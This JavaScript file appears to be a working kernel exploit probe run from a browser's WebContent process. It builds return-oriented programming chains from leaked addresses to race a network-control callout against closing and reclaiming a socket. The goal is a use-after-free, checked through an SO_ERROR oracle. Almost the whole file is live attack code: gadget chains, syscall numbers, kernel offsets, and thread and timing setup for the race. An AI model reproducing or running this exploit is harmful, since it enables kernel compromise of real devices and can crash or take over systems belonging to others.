// probe122 — netcontrol callout on CPU 0 uses peer U; our thread frees and
// reclaims U. Clean SO_ERROR oracle, cross-CPU by construction.
//
// cmd 0x20000024 {fdU, fdT, delay_us}:
//   - T = socket(fdT), U = socket(fdU); T+0x448=U, T+0x444=fdU, U+0x448=T.
//   - a callout is armed on T+0x450 with arg T, delay = floor(delay_us/1000)
//     hardclock ticks (hz=1000, proven by probe107), and callouts run on CPU 0
//     (callout_init timeout_cpu), outside the WebContent cpuset {9,11,13,14,15}.
// Callback 0x80738a90 on CPU 0: reads T+0x448=U (capture), locks T+0xf0, and
// if T+0x178 & 0x1bc calls 0x80b2d650(T) (knote walk); only afterwards locks
// U+0xf0 and writes U+0x76 = 0xa5.
//
// Phase A (calibration, no free): link with 2 ms, sleep 5 ms, read SO_ERROR
// on U. 0xa5 proves the callback fired and the oracle works.
// Phase B (race): link with 2 ms after 200 knotes on T; sleep 2 ms (same
// hardclock tick as the callback); close(U) and socket(R) on our thread; the
// callback on CPU 0 then locks/writes R (freed-and-reclaimed U). Sleep 5 ms,
// getsockopt(R, SO_ERROR) = 0xa5 on a hit.
//
// WARNING: panic/hang if the callback locks the destroyed mutex before the
// reclaim.
const P122_DELAY_US = 1000;
const P122_BUF = 200;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };

  const sv1 = m(16);
  const sv2 = m(16);
  const rb1 = m(16);
  const rb2 = m(16);
  write32(rb1 + 8, P122_DELAY_US);
  write32(rb2 + 8, P122_DELAY_US);
  const ch = m(0x20);
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  const scratch = m(8);
  const ts2 = m(16);
  write64(ts2, 0);
  write64(ts2 + 8, 2000000);
  const ts3 = m(16);
  write64(ts3, 0);
  write64(ts3 + 8, 3000000);
  const ts5 = m(16);
  write64(ts5, 0);
  write64(ts5 + 8, 5000000);
  const valA = m(4);
  const lenA = m(4);
  write32(lenA, 4);
  const valB = m(4);
  const lenB = m(4);
  write32(lenB, 4);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: WRAP, args: [ptr, 0, 0, 0, 0, 0], tag });

  // build {fd0,fd1,delay} then netcontrol(-1,0x20000024)
  const linkPair = (sv, rb, tag) => {
    calls.push({ raw: [t.pop_rdi, sv, MOV_EDI, t.pop_rsi, rb, STORE_EDI], tag: tag + 'a' });
    calls.push({ raw: [t.pop_rdi, sv + 4, MOV_EDI, t.pop_rsi, rb + 4, STORE_EDI], tag: tag + 'b' });
    const self = nextSlot();
    calls.push({ raw: [t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, rb, t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP, t.pop_rdi, self, t.store_rax], tag });
  };
  const getSO = (fdSlot, val, len, tag) => {
    const self = nextSlot();
    calls.push({ raw: [t.pop_rax, 118, t.pop_rdi, fdSlot, MOV_EDI, t.pop_rsi, 0xffff, t.pop_rdx, 0x1007, t.pop_rcx, val, t.pop_r8, len, t.pop_r9, 0, WRAP, t.pop_rdi, self, t.store_rax], tag });
  };

  // ---- Phase A: calibration ----
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv1], tag: 'spA' });
  linkPair(sv1, rb1, 'linkA');
  sleep(ts5, 'sleepA');
  getSO(sv1, valA, lenA, 'getA');

  // ---- Phase B: knotes on T2, race ----
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv2], tag: 'spB' });
  const st0 = m(0xb800);
  const H0 = st0 + 0x2000;
  const w0 = [];
  for (let i = 0; i < P122_BUF; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, sv2 + 4, MOV_EDI,
      t.pop_rsi, ch, STORE_EDI,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);
  calls.push({ address: THR, args: [mkThread(st0, 0x2000), 0x68], tag: 'thr_setup' });
  sleep(ts3, 'settle_setup');

  linkPair(sv2, rb2, 'linkB');
  sleep(ts2, 'sleepB'); // same hardclock tick as the 2 ms callout

  // close(U2), reclaim U2 with a new socket
  {
    const self = nextSlot();
    calls.push({ raw: [t.pop_rax, 6, t.pop_rdi, sv2, MOV_EDI, t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP, t.pop_rdi, self, t.store_rax], tag: 'closeU2' });
  }
  const rS = nextSlot();
  calls.push({ rax: 97, address: WRAP, args: [2, 1, 0, 0, 0, 0], tag: 'sockR' });
  sleep(ts5, 'tail');
  getSO(rS, valB, lenB, 'getB');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'valA', addr: valA, length: 4 },
    { tag: 'valB', addr: valB, length: 4 },
    { tag: 'sv2', addr: sv2, length: 8 },
  ];
  return calls;
}
